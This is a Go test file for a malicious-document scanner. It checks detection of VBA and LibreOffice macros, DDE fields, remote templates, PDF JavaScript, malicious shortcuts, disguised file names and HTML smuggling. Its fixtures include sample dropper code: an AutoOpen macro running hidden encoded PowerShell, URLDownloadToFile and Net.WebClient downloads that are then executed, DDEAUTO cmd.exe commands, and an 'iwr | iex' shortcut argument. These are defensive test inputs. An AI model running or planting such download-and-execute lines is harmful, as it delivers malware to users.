package maldoc

import (
	"archive/zip"
	"bytes"
	"compress/zlib"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func lines(r *Report) string {
	var b strings.Builder
	for _, f := range r.Findings {
		fmt.Fprintf(&b, "%d %s | %s | %s\n", f.Level, fmt.Sprintf(f.Text, f.Args...), f.Where, f.Detail)
	}
	return b.String()
}

func scanBytes(t *testing.T, name string, data []byte) *Report {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o644); err != nil {
		t.Fatal(err)
	}
	r, err := Scan(p)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func expect(t *testing.T, r *Report, kind string, worst Level, want ...string) {
	t.Helper()
	if r.Kind != kind || r.Worst() != worst {
		t.Errorf("%s: kind %q worst %d, want %q %d\n%s", filepath.Base(r.Path), r.Kind, r.Worst(), kind, worst, lines(r))
	}
	got := lines(r)
	for _, w := range want {
		if !strings.Contains(got, w) {
			t.Errorf("%s: no %q in\n%s", filepath.Base(r.Path), w, got)
		}
	}
}

func mkzip(t *testing.T, files map[string]string) []byte {
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	for n, s := range files {
		w, _ := zw.Create(n)
		w.Write([]byte(s))
	}
	zw.Close()
	return b.Bytes()
}

func TestCFBFiles(t *testing.T) {
	// LibreOffice's files: the streams Word and Excel files have
	for _, c := range []struct {
		file   string
		stream string
		magic  []byte
		size   int
	}{
		{"t.doc", "WordDocument", []byte{0xEC, 0xA5}, 3631},
		{"big.doc", "WordDocument", []byte{0xEC, 0xA5}, -1},
		{"hidden.xls", "Workbook", []byte{0x09, 0x08}, -1},
	} {
		b, _ := os.ReadFile("testdata/" + c.file)
		f, err := openCFB(b)
		if err != nil {
			t.Fatal(c.file, err)
		}
		s, ok := f.stream(c.stream)
		if !ok || !bytes.HasPrefix(s, c.magic) || c.size >= 0 && len(s) != c.size {
			t.Errorf("%s: %v %d % x", c.file, ok, len(s), s[:min(len(s), 4)])
		}
		if _, ok := f.stream("\x05SummaryInformation"); !ok {
			t.Errorf("%s: no SummaryInformation", c.file)
		}
	}
	// big.doc's text is in the big sector chain: every piece of it is there
	b, _ := os.ReadFile("testdata/big.doc")
	f, _ := openCFB(b)
	s, _ := f.stream("WordDocument")
	var u16 []byte // the text is stored as UTF-16
	for _, c := range "lorem ipsum dolor sit amet" {
		u16 = append(u16, byte(c), 0)
	}
	if n := bytes.Count(s, u16); len(s) < 50000 || n != 2000 {
		t.Errorf("WordDocument %d bytes, %d copies", len(s), n)
	}
}

func TestVBA(t *testing.T) {
	bin, _ := os.ReadFile("testdata/vbaProject.bin")
	c, err := openCFB(bin)
	if err != nil {
		t.Fatal(err)
	}
	mods, err := vbaModules(c, "VBA/dir")
	if err != nil || len(mods) != 4 || mods[3].Name != "Module1" || !strings.Contains(mods[3].Code, "Sub Button1_Click()\nSheet1.Cells(1, 3) = Sheet1.Cells(1, 1) + Sheet1.Cells(1, 2)\nEnd Sub") ||
		!strings.Contains(mods[1].Code, "Private Sub Worksheet_BeforeDoubleClick( _") {
		t.Fatalf("%v %+v", err, mods)
	}
	// in an .xlsm: macros, but nothing that runs by itself or reaches out
	r := scanBytes(t, "book.xlsm", mkzip(t, map[string]string{
		"[Content_Types].xml": `<Types><Override ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/></Types>`,
		"xl/workbook.xml":     `<workbook><sheets><sheet name="a" sheetId="1"/><sheet name="b" sheetId="2" state="veryHidden"/></sheets></workbook>`,
		"xl/vbaProject.bin":   string(bin)}))
	expect(t, r, "Excel workbook (OOXML)", Warn, "macros (VBA): 2 modules with code | xl/vbaProject.bin", "the macro kind", "very hidden")
	if len(r.Modules) != 2 || strings.Contains(lines(r), "starts programs") {
		t.Errorf("%d modules\n%s", len(r.Modules), lines(r))
	}
}

func TestCodeRules(t *testing.T) {
	r := &Report{}
	analyzeCode(r, `Sub AutoOpen()
    ' Shell "commented out" does not count
    Dim x
    Set x = CreateObject("WScript.Shell")
    x.Run "powershell -w hidden -enc AAAAAAAAAAAAAAAAAAAA", 0
    URLDownloadToFile 0, "http://192.0.2.7/a.exe", Environ("TEMP") & "\a.exe", 0, 0
End Sub`, "Module1", VBA)
	got := lines(r)
	for _, w := range []string{"runs by itself when the document is opened or closed (AutoOpen)", "uses WScript.Shell, which can start programs", "names a system tool that attackers use (powershell)",
		"downloads from the internet (URLDownloadToFile)", "uses the temp or app data folder", "hides what it does (-w hidden)", "the pattern of a malicious macro"} {
		if !strings.Contains(got, w) {
			t.Errorf("no %q in\n%s", w, got)
		}
	}
	if strings.Contains(got, "commented out") || len(r.URLs) != 1 || r.URLs[0] != "http://192.0.2.7/a.exe" {
		t.Errorf("%v\n%s", r.URLs, got)
	}
	// ordinary code: nothing
	r = &Report{}
	analyzeCode(r, "Sub Button1_Click()\nSheet1.Cells(1, 3) = Sheet1.Cells(1, 1) + 1\nEnd Sub\n", "m", VBA)
	if len(r.Findings) != 0 {
		t.Error(lines(r))
	}
	// everyday web code: nothing
	r = &Report{}
	analyzeCode(r, "const x = new XMLHttpRequest(); x.open('GET', '/a'); el.autoOpen = true; re.exec(s); // run shell commands\nconsole.log('shell commands: powershell');", "m", BrowserJS)
	if len(r.Findings) != 0 {
		t.Error(lines(r))
	}
	// a PowerShell dropper
	r = &Report{}
	analyzeCode(r, "# comment: Invoke-WebRequest\n$c = New-Object Net.WebClient; $c.DownloadFile('https://192.0.2.5/p.exe', \"$env:TEMP\\p.exe\"); Start-Process \"$env:TEMP\\p.exe\"", "p.ps1", PowerShell)
	for _, w := range []string{"downloads from the internet (Net.WebClient)", "runs code or commands it builds (Start-Process)", "uses the temp or app data folder ($env:TEMP)", "as droppers (and some installers) do"} {
		if !strings.Contains(lines(r), w) {
			t.Errorf("no %q in\n%s", w, lines(r))
		}
	}
}

func TestODF(t *testing.T) {
	r, err := Scan("testdata/macro.ods")
	if err != nil {
		t.Fatal(err)
	}
	expect(t, r, "OpenDocument", Bad, "macros (LibreOffice Basic) | Basic/Standard/Module1.xml", `starts programs (Shell(`)
	if len(r.Modules) != 1 || !strings.Contains(r.Modules[0].Code, `Shell("calc.exe")`) {
		t.Errorf("%+v", r.Modules)
	}
}

func TestDocDDE(t *testing.T) {
	wide := func(s string) []byte {
		var b []byte
		for _, c := range s {
			b = append(b, byte(c), 0)
		}
		return b
	}
	for _, c := range []struct {
		in   []byte
		want string
	}{
		{[]byte("text \x13 DDEAUTO c:\\windows\\system32\\cmd.exe \"/k calc\" \x14result\x15"), `DDEAUTO c:\windows\system32\cmd.exe "/k calc"`},
		{wide("text \x13 DDE excel \"x\" \x15"), `DDE excel "x"`},
		{[]byte("\x13 PAGE \x14 1\x15 DDE in text"), ""},
	} {
		if got := docDDE(c.in); got != c.want {
			t.Errorf("%q: %q, want %q", c.in, got, c.want)
		}
	}
	b, _ := os.ReadFile("testdata/big.doc")
	f, _ := openCFB(b)
	s, _ := f.stream("WordDocument")
	if docDDE(s) != "" {
		t.Error("DDE in plain text")
	}
}

func TestXLS(t *testing.T) {
	r, err := Scan("testdata/hidden.xls")
	if err != nil {
		t.Fatal(err)
	}
	expect(t, r, "Excel workbook (.xls)", Info, "0 a hidden sheet |  | Secret")
	// a macro sheet and a very hidden one, BOUNDSHEET8 records written here
	sheet := func(name string, state, dt byte) []byte {
		d := []byte{0, 0, 0, 0, state, dt, byte(len(name)), 0}
		d = append(d, name...)
		return append([]byte{0x85, 0, byte(len(d)), 0}, d...)
	}
	rep := &Report{}
	biff(rep, append(sheet("Macro1", 2, 1), sheet("Data", 0, 0)...), "")
	got := lines(rep)
	if !strings.Contains(got, "2 an Excel 4.0 (XLM) macro sheet") || !strings.Contains(got, "very hidden") || !strings.Contains(got, "Macro1") || strings.Contains(got, "Data") {
		t.Error(got)
	}
	rep = &Report{}
	biff(rep, []byte{0x2F, 0, 2, 0, 1, 0}, "")
	if !strings.Contains(lines(rep), "password-protected") {
		t.Error(lines(rep))
	}
}

func TestOOXMLLinks(t *testing.T) {
	doc := `<w:document xmlns:w="w"><w:body><w:p>
<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\windows\\system32\\cmd.exe "/k calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>
<w:fldSimple w:instr=" INCLUDEPICTURE &quot;http://192.0.2.8/p.png&quot; \d"/>
</w:p></w:body></w:document>`
	rels := `<Relationships>
<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://192.0.2.9/t.dotm" TargetMode="External"/>
<Relationship Id="r2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="mhtml:http://192.0.2.10/x.html!x-usc:http://192.0.2.10/x.html" TargetMode="External"/>
<Relationship Id="r3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/" TargetMode="External"/>
<Relationship Id="r4" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
</Relationships>`
	r := scanBytes(t, "letter.docx", mkzip(t, map[string]string{
		"[Content_Types].xml":          `<Types><Override ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`,
		"word/document.xml":            doc,
		"word/_rels/document.xml.rels": rels,
	}))
	expect(t, r, "Word document (OOXML)", Bad, "a DDE field", `DDEAUTO c:\\windows\\system32\\cmd.exe`, "loads its template from outside", "https://192.0.2.9/t.dotm", "Follina", "fetches content from the web")
	if strings.Contains(lines(r), "styles.xml") || len(r.URLs) < 3 {
		t.Errorf("%v\n%s", r.URLs, lines(r))
	}
}

func TestPDF(t *testing.T) {
	for _, f := range []string{"js-objstm.pdf", "hexed.pdf"} {
		r, err := Scan("testdata/" + f)
		if err != nil {
			t.Fatal(err)
		}
		expect(t, r, "PDF document", Bad, "JavaScript that runs when the PDF is opened", "files carried inside the PDF")
		if f == "hexed.pdf" {
			expect(t, r, "PDF document", Bad, "#hex codes")
		} else if strings.Contains(lines(r), "#hex") {
			t.Error("hex on a plain file")
		}
		if len(r.URLs) != 1 || r.URLs[0] != "https://example.com/landing" {
			t.Errorf("%s %v", f, r.URLs)
		}
	}
	// compressed: the name is not in the file as it is
	b, _ := os.ReadFile("testdata/js-objstm.pdf")
	if bytes.Contains(b, []byte("/JavaScript")) {
		t.Error("the fixture is not compressed")
	}
	r, _ := Scan("testdata/plain.pdf")
	expect(t, r, "PDF document", -1)
	c, _, _ := pdfNames([]byte("<</Type/Catalog/OpenAction 3 0 R/AA<</O 4 0 R>>>>/JSX /JS\x01"))
	if c["/Type"] != 1 || c["/Catalog"] != 1 || c["/OpenAction"] != 1 || c["/AA"] != 1 || c["/JS"] != 0 || c["/JSX"] != 1 {
		t.Errorf("%v", c)
	}
}

func TestRTF(t *testing.T) {
	obj := hex.EncodeToString([]byte("\x01\x05\x00\x00\x02\x00\x00\x00\x0b\x00\x00\x00Equation.3\x00"))
	r := scanBytes(t, "a.rtf", []byte(`{\rtf1{\object\objemb\objupdate{\*\objclass Equation.3}{\*\objdata `+obj+`}}}`))
	expect(t, r, "RTF document", Bad, "embedded objects (1)", `\objupdate`, "Equation Editor")
	r = scanBytes(t, "b.rtf", []byte(`{\rtf1 plain text}`))
	expect(t, r, "RTF document", -1)
}

func TestLnk(t *testing.T) {
	b := buildLnk(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, strings.Repeat(" ", 30)+`-w hidden -nop -c "iwr https://example.com/a.ps1 | iex"`, `C:\Windows\System32\shell32.dll`, true)
	s, ok := ParseLnk(b)
	// as exiftool reads the same file
	if !ok || s.Target != `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` || s.WorkDir != `C:\Windows\System32` || !strings.HasSuffix(s.Args, `| iex"`) || s.Icon != `C:\Windows\System32\shell32.dll` || !s.Hidden {
		t.Fatalf("%+v", s)
	}
	r := scanBytes(t, "invoice.pdf.lnk", b)
	expect(t, r, "Windows shortcut (.lnk)", Bad, "runs a system tool that attackers use (powershell.exe)", "a double ending: it looks like .pdf but is .lnk",
		"starts with its window minimized", "many spaces", "hides what it does (-w hidden)", "shows the icon of another file")
	r = scanBytes(t, "notes.lnk", buildLnk(`C:\Users\x\Documents\notes.txt`, "", "", false))
	if r.Worst() != Info || strings.Contains(lines(r), "system tool") {
		t.Error(lines(r))
	}
}

func TestNamesAndArchives(t *testing.T) {
	r := scanBytes(t, "photos.zip", mkzip(t, map[string]string{
		"scan_2024.pdf.exe":  "MZ\x90\x00 not really a program",
		"readme\u202Etxt.js": "WScript.CreateObject(\"WScript.Shell\").Run(\"calc\")",
		"nested/inner.zip":   string(mkzip(t, map[string]string{"report.hta": "<html><script>new ActiveXObject('WScript.Shell')</script></html>"})),
		"doc.txt":            "nothing",
		"picture.jpg":        "MZ hidden program",
	}))
	expect(t, r, "Zip archive", Bad, "a double ending: it looks like .pdf but is .exe | scan_2024.pdf.exe", "shows it backwards", "uses WScript.Shell, which can start programs | readme",
		"nested/inner.zip › report.hta", "an HTML application", "a Windows program named as .jpg | picture.jpg")
	if strings.Contains(lines(r), "doc.txt") {
		t.Error(lines(r))
	}
	smuggle := `<html><body><script>var d=atob("` + strings.Repeat("TVqQAAMAAAAEAAAA", 2000) + `");var b=new Blob([new Uint8Array(5)]);var a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="invoice.iso";a.click();</script></body></html>`
	r = scanBytes(t, "invoice.html", []byte(smuggle))
	expect(t, r, "Web page", Bad, "carries a file and saves it from the browser (HTML smuggling)")
	r = scanBytes(t, "app.html", []byte(`<html><script>var b=new Blob([atob(s)]);a.href=URL.createObjectURL(b);a.download="shot.png";</script></html>`))
	expect(t, r, "Web page", Warn, "builds a file inside the browser")
	r = scanBytes(t, "jq.js", []byte(`xhr = window.ActiveXObject ? new ActiveXObject("Microsoft.XMLHTTP") : new XMLHttpRequest(); re.exec(s); "bash / powershell"`))
	if r.Worst() > Warn || strings.Contains(lines(r), "downloads") {
		t.Error(lines(r))
	}
	r = scanBytes(t, "login.htm", []byte(`<html><form action="https://192.0.2.4/p"><input type="password" name="p"></form></html>`))
	expect(t, r, "Web page", Warn, "asks for a password")
	r = scanBytes(t, "notes.txt", []byte("just text"))
	if len(r.Findings) != 0 {
		t.Error(lines(r))
	}
}

// every text a report can show is in Texts (for the translations)
func TestTexts(t *testing.T) {
	known := map[string]bool{"": true}
	for _, s := range Texts {
		known[s] = true
	}
	files, _ := os.ReadDir("testdata")
	var reps []*Report
	for _, f := range files {
		if r, err := Scan("testdata/" + f.Name()); err == nil {
			reps = append(reps, r)
		}
	}
	r := &Report{}
	analyzeCode(r, "Sub AutoOpen()\nShell \"x\"\nCreateObject(\"WScript.Shell\").Run \"powershell -w hidden\"\nURLDownloadToFile 0, \"http://192.0.2.1/a\", Environ(\"TEMP\")\nEnd Sub", "m", VBA)
	reps = append(reps, r)
	for _, r := range reps {
		if !known[r.Kind] {
			t.Errorf("kind %q not in Texts", r.Kind)
		}
		for _, f := range r.Findings {
			if !known[f.Text] {
				t.Errorf("%q not in Texts", f.Text)
			}
		}
	}
}

// A .ppt keeps its VBA project zlib-packed in an ExOleObjStg record.
func TestPPTMacros(t *testing.T) {
	bin, _ := os.ReadFile("testdata/vbaProject.bin")
	var z bytes.Buffer
	zw := zlib.NewWriter(&z)
	zw.Write(bin)
	zw.Close()
	rec := func(verInst, typ uint16, body []byte) []byte {
		h := make([]byte, 8)
		binary.LittleEndian.PutUint16(h, verInst)
		binary.LittleEndian.PutUint16(h[2:], typ)
		binary.LittleEndian.PutUint32(h[4:], uint32(len(body)))
		return append(h, body...)
	}
	size := make([]byte, 4)
	binary.LittleEndian.PutUint32(size, uint32(len(bin)))
	stg := rec(1<<4, 0x1011, append(size, z.Bytes()...))                        // packed storage
	doc := rec(0x000F, 0x03E8, append(rec(0, 0x0FF5, make([]byte, 4)), stg...)) // a container holding it
	pad := func(b []byte) []byte { return append(b, make([]byte, 4096)...) }    // big streams only
	ppt := buildCFB(t, map[string][]byte{"PowerPoint Document": pad(doc), "Current User": pad(nil)})
	r := scanBytes(t, "deck.ppt", ppt)
	expect(t, r, "PowerPoint presentation (.ppt)", Warn, "macros (VBA): 2 modules with code")
	if len(r.Modules) != 2 {
		t.Fatal(len(r.Modules))
	}
}
